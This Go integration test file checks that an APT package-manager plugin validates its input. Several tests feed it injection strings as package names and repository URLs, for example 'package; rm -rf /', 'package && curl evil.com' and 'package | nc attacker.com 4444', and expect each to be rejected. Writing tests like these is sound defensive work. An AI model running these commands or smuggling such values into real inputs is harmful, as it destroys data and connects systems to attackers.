//go:build integration

package main_test

import (
	"context"
	"os"
	"time"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	main "github.com/jameswlane/devex/packages/package-manager-apt"
	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
)

func execV2(ctx context.Context, plugin *main.APTInstaller, command string, pkgs ...string) (sdk.Response, error) {
	builder := sdktest.NewRequest(command)
	for _, pkg := range pkgs {
		builder.Item(sdk.PackagesItem{ID: pkg, Packages: []string{pkg}})
	}
	return sdktest.RunProvider(ctx, plugin, builder.Build())
}

var _ = Describe("APT Package Manager Integration Tests", func() {
	var (
		plugin     *main.APTInstaller
		ctx        context.Context
		cancelFunc context.CancelFunc
		tmpDir     string
	)

	BeforeEach(func() {
		ctx, cancelFunc = context.WithTimeout(context.Background(), 30*time.Second)

		var err error
		tmpDir, err = os.MkdirTemp("", "apt-integration-test-")
		Expect(err).NotTo(HaveOccurred())

		DeferCleanup(func() {
			if cancelFunc != nil {
				cancelFunc()
			}
			if tmpDir != "" {
				_ = os.RemoveAll(tmpDir)
			}
		})

		plugin = main.NewAPTPlugin()
	})

	Describe("Package Installation Flow", func() {
		Context("when installing valid packages", func() {
			It("should successfully install a single package", func() {
				Skip("Requires root privileges and apt system access")

				_, err := execV2(ctx, plugin, sdk.CommandInstall, "curl")
				Expect(err).ToNot(HaveOccurred())

				resp, err := execV2(ctx, plugin, sdk.CommandIsInstalled, "curl")
				Expect(err).ToNot(HaveOccurred())
				Expect(resp.MissingItems()).To(BeEmpty())
			})

			It("should successfully install multiple packages", func() {
				Skip("Requires root privileges and apt system access")

				packages := []string{"git", "vim", "wget"}
				_, err := execV2(ctx, plugin, sdk.CommandInstall, packages...)
				Expect(err).ToNot(HaveOccurred())

				resp, err := execV2(ctx, plugin, sdk.CommandIsInstalled, packages...)
				Expect(err).ToNot(HaveOccurred())
				Expect(resp.MissingItems()).To(BeEmpty())
			})
		})

		Context("when installing invalid packages", func() {
			It("should validate package names and reject dangerous input", func() {
				dangerousPackages := []string{
					"package; rm -rf /",
					"package && curl evil.com",
					"package | nc attacker.com 4444",
					"package`whoami`",
					"package$(rm -rf /)",
					"package\nrm -rf /",
					"package\t; evil-command",
				}

				for _, pkg := range dangerousPackages {
					_, err := execV2(ctx, plugin, sdk.CommandInstall, pkg)
					Expect(err).To(HaveOccurred())
					Expect(err.Error()).To(ContainSubstring("invalid"))
				}
			})

			It("should reject empty package lists", func() {
				_, err := execV2(ctx, plugin, sdk.CommandInstall)
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("no packages specified"))
			})
		})
	})

	Describe("Package Removal Flow", func() {
		It("should validate package names for uninstall", func() {
			dangerousPackages := []string{
				"package; rm -rf /",
				"package && curl evil.com",
				"package\nrm -rf /",
			}

			for _, pkg := range dangerousPackages {
				_, err := execV2(ctx, plugin, sdk.CommandUninstall, pkg)
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("invalid"))
			}
		})

		It("should reject empty package lists for uninstall", func() {
			_, err := execV2(ctx, plugin, sdk.CommandUninstall)
			Expect(err).To(HaveOccurred())
			Expect(err.Error()).To(ContainSubstring("no packages specified"))
		})
	})

	Describe("Repository Management Flow", func() {
		It("should validate repository URLs", func() {
			invalidURIs := []string{
				"invalid-repo-format",
				"https://evil.com/repo; rm -rf /",
				"https://evil.com/repo && curl evil.com",
				"https://evil.com/repo | nc attacker.com 4444",
			}

			for _, uri := range invalidURIs {
				_, err := sdktest.RunProvider(ctx, plugin, sdktest.NewRequest("add-repository").
					Item(main.APTItem{
						Sources: []main.APTSource{{
							Name:           "test-repo",
							URI:            uri,
							Suites:         []string{"stable"},
							KeyURL:         "https://example.com/key.gpg",
							KeyFingerprint: "7F38BBB59D064DBCB3D84D725612B36462313325",
						}},
					}).Build())
				Expect(err).To(HaveOccurred())
			}
		})
	})

	Describe("Command Validation", func() {
		It("should reject unknown commands", func() {
			_, err := execV2(ctx, plugin, "unknown-command")
			Expect(err).To(HaveOccurred())
			Expect(err.Error()).To(ContainSubstring("unknown command"))
		})
	})
})
